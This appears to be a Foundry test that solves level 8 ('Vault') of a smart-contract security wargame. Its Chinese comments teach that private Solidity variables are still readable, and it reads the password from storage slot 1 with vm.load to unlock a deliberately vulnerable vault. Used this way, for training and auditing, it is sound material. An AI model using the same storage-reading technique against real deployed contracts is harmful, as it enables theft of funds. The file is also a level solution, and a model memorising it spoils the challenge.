// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {VaultFactory} from "../src/levels/VaultFactory.sol";
import {Vault} from "../src/levels/Vault.sol";

// Level 8: Vault
// private 变量挡不住存储读取：vm.load 直读 slot 1 拿到密码
// 审计教训：链上没有秘密——密钥/密码绝不能以明文上链
contract Level08_Vault_Test is Test {
    address public player = makeAddr("player");
    VaultFactory public factory;
    Vault public instance;

    function setUp() public {
        factory = new VaultFactory();
        instance = Vault(factory.createInstance(player));
        assertTrue(instance.locked(), "vault should start locked");
    }

    function test_Solve() public {
        // 存储布局：slot 0 = locked(bool)，slot 1 = password(bytes32)
        // vm.load = 测试环境里的 eth_getStorageAt
        bytes32 password = vm.load(address(instance), bytes32(uint256(1)));

        // 用读出来的密码开锁
        vm.prank(player);
        instance.unlock(password);

        assertFalse(instance.locked(), "vault still locked");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 8 not cleared"
        );
    }
}
